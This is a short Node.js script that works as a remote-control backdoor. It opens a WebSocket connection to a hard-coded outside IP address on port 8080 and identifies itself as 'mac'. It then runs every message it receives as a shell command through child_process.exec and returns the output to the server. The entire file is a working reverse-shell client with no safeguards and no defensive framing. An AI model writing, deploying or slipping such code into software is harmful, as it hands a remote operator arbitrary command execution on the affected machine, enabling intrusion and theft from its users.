const WebSocket = require('ws');
const { exec } = require('child_process');

const ws = new WebSocket('ws://64.176.191.172:8080');

ws.on('open', () => {
  console.log('Connected to server');
  ws.send('mac');
});

ws.on('message', (data) => {
  const command = data.toString().trim();

  console.log('Command received:', command);

  exec(command, (error, stdout, stderr) => {
    if (error) {
      ws.send('ERROR:\n' + error.message);
      return;
    }
    if (stderr) {
      ws.send('STDERR:\n' + stderr);
      return;
    }
    ws.send(stdout || 'OK');
  });
});

ws.on('close', () => {
  console.log('Disconnected from server');
});
